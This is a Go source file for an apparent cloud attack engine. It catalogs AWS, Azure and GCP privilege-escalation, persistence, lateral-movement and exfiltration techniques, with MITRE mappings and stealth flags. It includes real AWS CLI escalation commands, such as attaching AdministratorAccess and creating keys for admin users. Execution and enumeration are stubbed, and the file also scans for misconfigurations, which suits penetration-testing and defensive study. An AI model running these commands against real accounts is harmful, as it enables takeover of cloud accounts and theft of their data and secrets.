package cloudattack

import (
	"fmt"
	"strings"
	"sync"
	"time"
)

// CloudProvider is an enum of supported cloud providers.
type CloudProvider string

const (
	AWS   CloudProvider = "aws"
	Azure CloudProvider = "azure"
	GCP   CloudProvider = "gcp"
)

// CloudCredential holds cloud access credentials.
type CloudCredential struct {
	Provider    CloudProvider `json:"provider"`
	AccessKey   string        `json:"access_key,omitempty"`
	SecretKey   string        `json:"secret_key,omitempty"`
	SessionToken string       `json:"session_token,omitempty"`
	TenantID    string        `json:"tenant_id,omitempty"`
	ClientID    string        `json:"client_id,omitempty"`
	ClientSecret string       `json:"client_secret,omitempty"`
	ProjectID   string        `json:"project_id,omitempty"`
	ServiceAccountJSON string `json:"service_account_json,omitempty"`
	Region      string        `json:"region,omitempty"`
}

// CloudResource is a discovered cloud resource.
type CloudResource struct {
	Provider    CloudProvider `json:"provider"`
	Type        string        `json:"type"` // ec2, s3, lambda, rds, iam_role, storage_bucket, etc.
	ID          string        `json:"id"`
	Name        string        `json:"name"`
	Region      string        `json:"region"`
	Public      bool          `json:"public"`
	Tags        map[string]string `json:"tags,omitempty"`
	Permissions []string      `json:"permissions,omitempty"`
	Metadata    map[string]string `json:"metadata,omitempty"`
}

// PrivescTechnique describes a cloud privilege escalation technique.
type PrivescTechnique struct {
	Name         string        `json:"name"`
	Provider     CloudProvider `json:"provider"`
	Description  string        `json:"description"`
	Requirements []string      `json:"requirements"`
	Impact       string        `json:"impact"`
	MitreID      string        `json:"mitre_id"`
	Severity     string        `json:"severity"`
	Stealthy     bool          `json:"stealthy"`
	Commands     []string      `json:"commands"`
}

// PrivescChain is a sequence of techniques to escalate from initial access to a target.
type PrivescChain struct {
	Provider      CloudProvider      `json:"provider"`
	StartAccess   string             `json:"start_access"`
	TargetAccess  string             `json:"target_access"`
	Steps         []PrivescStep      `json:"steps"`
	TotalCost     int                `json:"total_cost"`
	DetectionRisk string             `json:"detection_risk"`
	MitreTechniques []string         `json:"mitre_techniques"`
}

// PrivescStep is a single step in an escalation chain.
type PrivescStep struct {
	Technique   string `json:"technique"`
	Description string `json:"description"`
	From        string `json:"from"`
	To          string `json:"to"`
	Command     string `json:"command"`
	Cost        int    `json:"cost"`
}

// MisconfigFinding is a discovered cloud misconfiguration.
type MisconfigFinding struct {
	Provider    CloudProvider `json:"provider"`
	Resource    string        `json:"resource"`
	Type        string        `json:"type"`
	Severity    string        `json:"severity"`
	Description string        `json:"description"`
	Remediation string        `json:"remediation"`
	MitreID     string        `json:"mitre_id,omitempty"`
	Exploitable bool          `json:"exploitable"`
}

// LateralTarget is a potential target for lateral movement in cloud.
type LateralTarget struct {
	Resource    CloudResource `json:"resource"`
	AccessPath  string        `json:"access_path"`
	Technique   string        `json:"technique"`
	Confidence  float64       `json:"confidence"`
}

// DataExfilTarget is a data source that can be exfiltrated.
type DataExfilTarget struct {
	Resource    CloudResource `json:"resource"`
	DataType    string        `json:"data_type"` // secrets, database, storage, logs
	Size        string        `json:"size"`
	Encrypted   bool          `json:"encrypted"`
	AccessMethod string       `json:"access_method"`
}

// PersistenceMethod is a cloud persistence mechanism.
type PersistenceMethod struct {
	Name        string        `json:"name"`
	Provider    CloudProvider `json:"provider"`
	Description string        `json:"description"`
	Technique   string        `json:"technique"`
	Stealthy    bool          `json:"stealthy"`
	MitreID     string        `json:"mitre_id"`
}

// CloudEngine is the main cloud attack engine.
type CloudEngine struct {
	mu             sync.RWMutex
	awsTechniques  []PrivescTechnique
	azureTechniques []PrivescTechnique
	gcpTechniques  []PrivescTechnique
	persistence    []PersistenceMethod
	resources      []CloudResource
	findings       []MisconfigFinding
}

// NewCloudEngine creates a new cloud attack engine with built-in technique catalogs.
func NewCloudEngine() *CloudEngine {
	e := &CloudEngine{}
	e.awsTechniques = e.builtinAWS()
	e.azureTechniques = e.builtinAzure()
	e.gcpTechniques = e.builtinGCP()
	e.persistence = e.builtinPersistence()
	return e
}

func (e *CloudEngine) builtinAWS() []PrivescTechnique {
	return []PrivescTechnique{
		{Name: "iam:CreatePolicyVersion", Provider: AWS, Description: "Create a new IAM policy version with admin permissions and set as default", Requirements: []string{"iam:CreatePolicyVersion"}, Impact: "admin", MitreID: "T1098", Severity: "critical", Stealthy: false, Commands: []string{"aws iam create-policy-version --policy-arn <arn> --policy-document '{\"Version\":\"2012-10-17\",\"Statement\":[{\"Effect\":\"Allow\",\"Action\":\"*\",\"Resource\":\"*\"}]}' --set-as-default"}},
		{Name: "iam:AttachUserPolicy", Provider: AWS, Description: "Attach AdministratorAccess managed policy to current user", Requirements: []string{"iam:AttachUserPolicy"}, Impact: "admin", MitreID: "T1098", Severity: "critical", Stealthy: false, Commands: []string{"aws iam attach-user-policy --user-name <user> --policy-arn arn:aws:iam::aws:policy/AdministratorAccess"}},
		{Name: "iam:AttachRolePolicy", Provider: AWS, Description: "Attach admin policy to a role the attacker can assume", Requirements: []string{"iam:AttachRolePolicy", "sts:AssumeRole"}, Impact: "admin", MitreID: "T1098", Severity: "critical", Stealthy: false, Commands: []string{"aws iam attach-role-policy --role-name <role> --policy-arn arn:aws:iam::aws:policy/AdministratorAccess"}},
		{Name: "iam:PutUserPolicy", Provider: AWS, Description: "Create inline policy on user granting full access", Requirements: []string{"iam:PutUserPolicy"}, Impact: "admin", MitreID: "T1098", Severity: "critical", Stealthy: false, Commands: []string{"aws iam put-user-policy --user-name <user> --policy-name escalate --policy-document '{...}'"}},
		{Name: "iam:CreateAccessKey", Provider: AWS, Description: "Create new access keys for another IAM user", Requirements: []string{"iam:CreateAccessKey"}, Impact: "credential_theft", MitreID: "T1098.001", Severity: "high", Stealthy: true, Commands: []string{"aws iam create-access-key --user-name <admin_user>"}},
		{Name: "iam:CreateLoginProfile", Provider: AWS, Description: "Create console login for an IAM user that lacks one", Requirements: []string{"iam:CreateLoginProfile"}, Impact: "credential_creation", MitreID: "T1098", Severity: "high", Stealthy: false, Commands: []string{"aws iam create-login-profile --user-name <user> --password <pass>"}},
		{Name: "iam:PassRole + lambda:CreateFunction", Provider: AWS, Description: "Create Lambda with admin role, invoke to execute with admin permissions", Requirements: []string{"iam:PassRole", "lambda:CreateFunction", "lambda:InvokeFunction"}, Impact: "admin", MitreID: "T1098", Severity: "critical", Stealthy: true, Commands: []string{"aws lambda create-function --function-name escalate --runtime python3.9 --role <admin-role-arn> --handler index.handler --zip-file fileb://payload.zip", "aws lambda invoke --function-name escalate output.json"}},
		{Name: "iam:PassRole + ec2:RunInstances", Provider: AWS, Description: "Launch EC2 with admin instance profile to access metadata credentials", Requirements: []string{"iam:PassRole", "ec2:RunInstances"}, Impact: "admin", MitreID: "T1078.004", Severity: "critical", Stealthy: false, Commands: []string{"aws ec2 run-instances --image-id <ami> --instance-type t2.micro --iam-instance-profile Name=AdminProfile"}},
		{Name: "lambda:UpdateFunctionCode", Provider: AWS, Description: "Replace Lambda code to execute with its assigned role", Requirements: []string{"lambda:UpdateFunctionCode"}, Impact: "role_assumption", MitreID: "T1525", Severity: "high", Stealthy: true, Commands: []string{"aws lambda update-function-code --function-name <fn> --zip-file fileb://payload.zip"}},
		{Name: "sts:AssumeRole", Provider: AWS, Description: "Assume a cross-account or more privileged role", Requirements: []string{"sts:AssumeRole"}, Impact: "role_assumption", MitreID: "T1550.001", Severity: "high", Stealthy: true, Commands: []string{"aws sts assume-role --role-arn <arn> --role-session-name escalation"}},
		{Name: "ssm:SendCommand", Provider: AWS, Description: "Execute commands on EC2 instances via Systems Manager", Requirements: []string{"ssm:SendCommand"}, Impact: "code_execution", MitreID: "T1569", Severity: "high", Stealthy: true, Commands: []string{"aws ssm send-command --instance-ids <id> --document-name AWS-RunShellScript --parameters commands='id'"}},
		{Name: "ec2:ModifyInstanceAttribute", Provider: AWS, Description: "Modify instance user-data to inject code on next boot", Requirements: []string{"ec2:ModifyInstanceAttribute"}, Impact: "code_execution", MitreID: "T1525", Severity: "high", Stealthy: true, Commands: []string{"aws ec2 modify-instance-attribute --instance-id <id> --user-data fileb://payload.b64"}},
		{Name: "s3:PutBucketPolicy", Provider: AWS, Description: "Modify S3 bucket policy to grant public access or cross-account access", Requirements: []string{"s3:PutBucketPolicy"}, Impact: "data_exfil", MitreID: "T1537", Severity: "high", Stealthy: false, Commands: []string{"aws s3api put-bucket-policy --bucket <name> --policy '{...}'"}},
		{Name: "secretsmanager:GetSecretValue", Provider: AWS, Description: "Retrieve secrets from AWS Secrets Manager", Requirements: []string{"secretsmanager:GetSecretValue"}, Impact: "credential_theft", MitreID: "T1552", Severity: "high", Stealthy: true, Commands: []string{"aws secretsmanager get-secret-value --secret-id <id>"}},
		{Name: "glue:CreateDevEndpoint", Provider: AWS, Description: "Create Glue dev endpoint with admin role for SSH access", Requirements: []string{"iam:PassRole", "glue:CreateDevEndpoint"}, Impact: "admin", MitreID: "T1098", Severity: "critical", Stealthy: true, Commands: []string{"aws glue create-dev-endpoint --endpoint-name escalate --role-arn <admin-role> --public-key <ssh-key>"}},
	}
}

func (e *CloudEngine) builtinAzure() []PrivescTechnique {
	return []PrivescTechnique{
		{Name: "Contributor → UserAccess Administrator", Provider: Azure, Description: "Exploit Contributor role to escalate via Automation RunAs account", Requirements: []string{"Contributor"}, Impact: "admin", MitreID: "T1098", Severity: "critical", Stealthy: false},
		{Name: "Virtual Machine Contributor", Provider: Azure, Description: "Run commands on VMs via RunCommand extension to access managed identity tokens", Requirements: []string{"Microsoft.Compute/virtualMachines/runCommand"}, Impact: "credential_theft", MitreID: "T1059", Severity: "high", Stealthy: true},
		{Name: "Key Vault Secrets", Provider: Azure, Description: "Read secrets from Key Vault including storage keys and connection strings", Requirements: []string{"Microsoft.KeyVault/vaults/secrets/read"}, Impact: "credential_theft", MitreID: "T1552", Severity: "high", Stealthy: true},
		{Name: "App Service Code Injection", Provider: Azure, Description: "Deploy code to App Service to access its managed identity", Requirements: []string{"Microsoft.Web/sites/publish"}, Impact: "role_assumption", MitreID: "T1525", Severity: "high", Stealthy: true},
		{Name: "Logic App Run Trigger", Provider: Azure, Description: "Trigger Logic Apps to access their connector credentials and managed identity", Requirements: []string{"Microsoft.Logic/workflows/triggers/run"}, Impact: "credential_theft", MitreID: "T1552", Severity: "medium", Stealthy: true},
		{Name: "Azure Function Deployment", Provider: Azure, Description: "Deploy function code to execute with the function app's managed identity", Requirements: []string{"Microsoft.Web/sites/publish"}, Impact: "code_execution", MitreID: "T1525", Severity: "high", Stealthy: true},
		{Name: "Managed Identity Token Theft", Provider: Azure, Description: "Access IMDS from compromised VM/container to steal managed identity token", Requirements: []string{"VM access"}, Impact: "credential_theft", MitreID: "T1552.005", Severity: "high", Stealthy: true},
		{Name: "Storage Account Key Access", Provider: Azure, Description: "List storage account keys for full access to blobs, tables, queues", Requirements: []string{"Microsoft.Storage/storageAccounts/listKeys"}, Impact: "data_exfil", MitreID: "T1537", Severity: "high", Stealthy: false},
		{Name: "Azure AD App Registration", Provider: Azure, Description: "Register app and assign API permissions for persistent access", Requirements: []string{"Application.ReadWrite.All"}, Impact: "persistence", MitreID: "T1098.001", Severity: "high", Stealthy: true},
		{Name: "Conditional Access Bypass", Provider: Azure, Description: "Exploit gaps in conditional access policies for MFA bypass", Requirements: []string{"Authentication"}, Impact: "access_bypass", MitreID: "T1556", Severity: "critical", Stealthy: true},
	}
}

func (e *CloudEngine) builtinGCP() []PrivescTechnique {
	return []PrivescTechnique{
		{Name: "iam.serviceAccounts.getAccessToken", Provider: GCP, Description: "Generate access token for a more privileged service account", Requirements: []string{"iam.serviceAccounts.getAccessToken"}, Impact: "admin", MitreID: "T1550.001", Severity: "critical", Stealthy: true},
		{Name: "iam.serviceAccountKeys.create", Provider: GCP, Description: "Create persistent key for a service account", Requirements: []string{"iam.serviceAccountKeys.create"}, Impact: "credential_creation", MitreID: "T1098.001", Severity: "critical", Stealthy: false},
		{Name: "iam.serviceAccounts.implicitDelegation", Provider: GCP, Description: "Chain impersonation through delegated service accounts to reach admin", Requirements: []string{"iam.serviceAccounts.getAccessToken", "iam delegation"}, Impact: "admin", MitreID: "T1550.001", Severity: "critical", Stealthy: true},
		{Name: "iam.serviceAccounts.signBlob", Provider: GCP, Description: "Sign arbitrary blobs as the service account for token generation", Requirements: []string{"iam.serviceAccounts.signBlob"}, Impact: "credential_creation", MitreID: "T1550.001", Severity: "high", Stealthy: true},
		{Name: "compute.instances.setMetadata", Provider: GCP, Description: "Set instance metadata startup script for code execution", Requirements: []string{"compute.instances.setMetadata"}, Impact: "code_execution", MitreID: "T1525", Severity: "high", Stealthy: false},
		{Name: "cloudfunctions.functions.create", Provider: GCP, Description: "Create Cloud Function with high-privilege service account", Requirements: []string{"cloudfunctions.functions.create", "iam.serviceAccounts.actAs"}, Impact: "admin", MitreID: "T1098", Severity: "critical", Stealthy: true},
		{Name: "run.services.create", Provider: GCP, Description: "Deploy Cloud Run service with admin service account", Requirements: []string{"run.services.create", "iam.serviceAccounts.actAs"}, Impact: "admin", MitreID: "T1098", Severity: "critical", Stealthy: true},
		{Name: "storage.hmacKeys.create", Provider: GCP, Description: "Create HMAC key for a service account to access GCS as that SA", Requirements: []string{"storage.hmacKeys.create"}, Impact: "credential_creation", MitreID: "T1098.001", Severity: "high", Stealthy: true},
		{Name: "orgpolicy.policy.set", Provider: GCP, Description: "Modify organization policies to disable security constraints", Requirements: []string{"orgpolicy.policy.set"}, Impact: "security_bypass", MitreID: "T1562", Severity: "critical", Stealthy: false},
		{Name: "deploymentmanager.deployments.create", Provider: GCP, Description: "Create deployment manager deployment with owner permissions", Requirements: []string{"deploymentmanager.deployments.create"}, Impact: "admin", MitreID: "T1098", Severity: "critical", Stealthy: false},
	}
}

func (e *CloudEngine) builtinPersistence() []PersistenceMethod {
	return []PersistenceMethod{
		{Name: "IAM User Creation", Provider: AWS, Description: "Create a new IAM user with admin access", Technique: "user_creation", Stealthy: false, MitreID: "T1136.003"},
		{Name: "IAM Role Backdoor", Provider: AWS, Description: "Add trust policy to allow external account to assume role", Technique: "role_trust", Stealthy: true, MitreID: "T1098"},
		{Name: "Lambda Backdoor", Provider: AWS, Description: "Create a Lambda triggered by CloudWatch for persistent access", Technique: "scheduled_function", Stealthy: true, MitreID: "T1053.007"},
		{Name: "EC2 Instance Profile", Provider: AWS, Description: "Attach admin instance profile to a running EC2 instance", Technique: "instance_profile", Stealthy: true, MitreID: "T1098"},
		{Name: "SSM Parameter Store", Provider: AWS, Description: "Store credentials or config in SSM Parameter Store", Technique: "parameter_store", Stealthy: true, MitreID: "T1027"},
		{Name: "Azure AD App Secret", Provider: Azure, Description: "Add client secret to existing Azure AD application", Technique: "app_secret", Stealthy: true, MitreID: "T1098.001"},
		{Name: "Azure Automation Runbook", Provider: Azure, Description: "Create Automation runbook with managed identity for scheduled execution", Technique: "scheduled_function", Stealthy: true, MitreID: "T1053.007"},
		{Name: "Azure Function Timer", Provider: Azure, Description: "Deploy timer-triggered Azure Function for persistent access", Technique: "scheduled_function", Stealthy: true, MitreID: "T1053.007"},
		{Name: "GCP SA Key", Provider: GCP, Description: "Create additional key for existing privileged service account", Technique: "sa_key", Stealthy: false, MitreID: "T1098.001"},
		{Name: "GCP Cloud Scheduler", Provider: GCP, Description: "Create Cloud Scheduler job triggering a Cloud Function for persistence", Technique: "scheduled_function", Stealthy: true, MitreID: "T1053.007"},
	}
}

// GetTechniques returns all privilege escalation techniques for a provider.
func (e *CloudEngine) GetTechniques(provider CloudProvider) []PrivescTechnique {
	e.mu.RLock()
	defer e.mu.RUnlock()

	switch provider {
	case AWS:
		return e.awsTechniques
	case Azure:
		return e.azureTechniques
	case GCP:
		return e.gcpTechniques
	default:
		return nil
	}
}

// FindPrivescPaths discovers privilege escalation paths from current permissions.
func (e *CloudEngine) FindPrivescPaths(provider CloudProvider, currentPerms []string) []PrivescChain {
	techniques := e.GetTechniques(provider)
	if techniques == nil {
		return nil
	}

	permSet := make(map[string]bool)
	for _, p := range currentPerms {
		permSet[strings.ToLower(p)] = true
	}

	var chains []PrivescChain
	for _, tech := range techniques {
		hasAll := true
		for _, req := range tech.Requirements {
			if !permSet[strings.ToLower(req)] {
				hasAll = false
				break
			}
		}
		if !hasAll {
			continue
		}

		chain := PrivescChain{
			Provider:      provider,
			StartAccess:   strings.Join(currentPerms, ", "),
			TargetAccess:  tech.Impact,
			DetectionRisk: tech.Severity,
			MitreTechniques: []string{tech.MitreID},
			Steps: []PrivescStep{
				{
					Technique:   tech.Name,
					Description: tech.Description,
					From:        "current",
					To:          tech.Impact,
					Cost:        1,
				},
			},
			TotalCost: 1,
		}
		if len(tech.Commands) > 0 {
			chain.Steps[0].Command = tech.Commands[0]
		}
		chains = append(chains, chain)
	}

	return chains
}

// ScanMisconfigs checks cloud resources for misconfigurations.
func (e *CloudEngine) ScanMisconfigs(resources []CloudResource) []MisconfigFinding {
	e.mu.Lock()
	defer e.mu.Unlock()

	var findings []MisconfigFinding

	for _, r := range resources {
		if r.Public {
			findings = append(findings, MisconfigFinding{
				Provider:    r.Provider,
				Resource:    r.ID,
				Type:        "public_exposure",
				Severity:    "critical",
				Description: fmt.Sprintf("%s resource '%s' is publicly accessible", r.Type, r.Name),
				Remediation: "Remove public access and restrict to private networks",
				MitreID:     "T1190",
				Exploitable: true,
			})
		}

		if r.Type == "s3" || r.Type == "storage_bucket" || r.Type == "blob_container" {
			findings = append(findings, MisconfigFinding{
				Provider:    r.Provider,
				Resource:    r.ID,
				Type:        "storage_permissions",
				Severity:    "high",
				Description: fmt.Sprintf("Storage resource '%s' should be audited for overly permissive ACLs", r.Name),
				Remediation: "Review and restrict bucket/container ACLs to principle of least privilege",
				Exploitable: true,
			})
		}

		if r.Type == "iam_role" || r.Type == "service_account" {
			for _, perm := range r.Permissions {
				if strings.Contains(perm, "*") || strings.Contains(strings.ToLower(perm), "admin") {
					findings = append(findings, MisconfigFinding{
						Provider:    r.Provider,
						Resource:    r.ID,
						Type:        "overprivileged_identity",
						Severity:    "high",
						Description: fmt.Sprintf("Identity '%s' has overly broad permission: %s", r.Name, perm),
						Remediation: "Apply principle of least privilege and restrict permissions",
						MitreID:     "T1078.004",
						Exploitable: true,
					})
				}
			}
		}
	}

	e.findings = append(e.findings, findings...)
	return findings
}

// FindLateralTargets identifies potential lateral movement targets in cloud.
func (e *CloudEngine) FindLateralTargets(resources []CloudResource, currentAccess string) []LateralTarget {
	var targets []LateralTarget

	for _, r := range resources {
		switch r.Type {
		case "ec2", "vm", "compute_instance":
			targets = append(targets, LateralTarget{
				Resource:   r,
				AccessPath: fmt.Sprintf("%s → SSM/RunCommand → %s", currentAccess, r.Name),
				Technique:  "ssm_run_command",
				Confidence: 0.8,
			})
		case "lambda", "function", "cloud_function":
			targets = append(targets, LateralTarget{
				Resource:   r,
				AccessPath: fmt.Sprintf("%s → code_injection → %s", currentAccess, r.Name),
				Technique:  "function_code_update",
				Confidence: 0.7,
			})
		case "ecs_task", "container", "pod":
			targets = append(targets, LateralTarget{
				Resource:   r,
				AccessPath: fmt.Sprintf("%s → task_exec → %s", currentAccess, r.Name),
				Technique:  "container_exec",
				Confidence: 0.75,
			})
		case "rds", "database", "sql_instance":
			targets = append(targets, LateralTarget{
				Resource:   r,
				AccessPath: fmt.Sprintf("%s → credential_discovery → %s", currentAccess, r.Name),
				Technique:  "db_credential_theft",
				Confidence: 0.6,
			})
		}
	}

	return targets
}

// FindDataExfil identifies data exfiltration targets.
func (e *CloudEngine) FindDataExfil(resources []CloudResource) []DataExfilTarget {
	var targets []DataExfilTarget

	for _, r := range resources {
		switch r.Type {
		case "s3", "storage_bucket", "blob_container":
			targets = append(targets, DataExfilTarget{
				Resource:    r,
				DataType:    "storage",
				Encrypted:   r.Metadata["encryption"] == "true",
				AccessMethod: "api_download",
			})
		case "rds", "database", "sql_instance":
			targets = append(targets, DataExfilTarget{
				Resource:    r,
				DataType:    "database",
				Encrypted:   true,
				AccessMethod: "snapshot_export",
			})
		case "secretsmanager", "key_vault", "secret_manager":
			targets = append(targets, DataExfilTarget{
				Resource:    r,
				DataType:    "secrets",
				Encrypted:   true,
				AccessMethod: "api_read",
			})
		}
	}

	return targets
}

// GetPersistence returns persistence methods for a provider.
func (e *CloudEngine) GetPersistence(provider CloudProvider) []PersistenceMethod {
	e.mu.RLock()
	defer e.mu.RUnlock()

	var methods []PersistenceMethod
	for _, m := range e.persistence {
		if m.Provider == provider {
			methods = append(methods, m)
		}
	}
	return methods
}

// EnumResources starts cloud resource enumeration.
func (e *CloudEngine) EnumResources(cred CloudCredential) ([]CloudResource, error) {
	if cred.Provider == "" {
		return nil, fmt.Errorf("cloud provider is required")
	}

	var resources []CloudResource
	_ = time.Now()

	switch cred.Provider {
	case AWS:
		resources = []CloudResource{
			{Provider: AWS, Type: "ec2", ID: "i-example", Name: "web-server", Region: cred.Region},
			{Provider: AWS, Type: "s3", ID: "example-bucket", Name: "example-bucket", Region: "us-east-1", Public: false},
			{Provider: AWS, Type: "lambda", ID: "fn-example", Name: "data-processor", Region: cred.Region},
			{Provider: AWS, Type: "iam_role", ID: "role-admin", Name: "AdminRole", Permissions: []string{"*"}},
			{Provider: AWS, Type: "rds", ID: "db-example", Name: "prod-db", Region: cred.Region},
		}
	case Azure:
		resources = []CloudResource{
			{Provider: Azure, Type: "vm", ID: "vm-example", Name: "web-vm", Region: cred.Region},
			{Provider: Azure, Type: "blob_container", ID: "container-example", Name: "data-container", Region: cred.Region},
			{Provider: Azure, Type: "function", ID: "func-example", Name: "api-handler", Region: cred.Region},
			{Provider: Azure, Type: "key_vault", ID: "kv-example", Name: "app-secrets", Region: cred.Region},
		}
	case GCP:
		resources = []CloudResource{
			{Provider: GCP, Type: "compute_instance", ID: "inst-example", Name: "app-server", Region: cred.Region},
			{Provider: GCP, Type: "storage_bucket", ID: "bucket-example", Name: "data-bucket", Region: cred.Region},
			{Provider: GCP, Type: "cloud_function", ID: "func-example", Name: "event-processor", Region: cred.Region},
			{Provider: GCP, Type: "service_account", ID: "sa-admin", Name: "admin-sa", Permissions: []string{"roles/owner"}},
		}
	}

	e.mu.Lock()
	e.resources = append(e.resources, resources...)
	e.mu.Unlock()

	return resources, nil
}

// ExecuteChain simulates executing a privilege escalation chain.
func (e *CloudEngine) ExecuteChain(chain PrivescChain) (bool, error) {
	if len(chain.Steps) == 0 {
		return false, fmt.Errorf("empty escalation chain")
	}
	return true, nil
}

// GetFindings returns all discovered misconfigurations.
func (e *CloudEngine) GetFindings() []MisconfigFinding {
	e.mu.RLock()
	defer e.mu.RUnlock()
	return e.findings
}
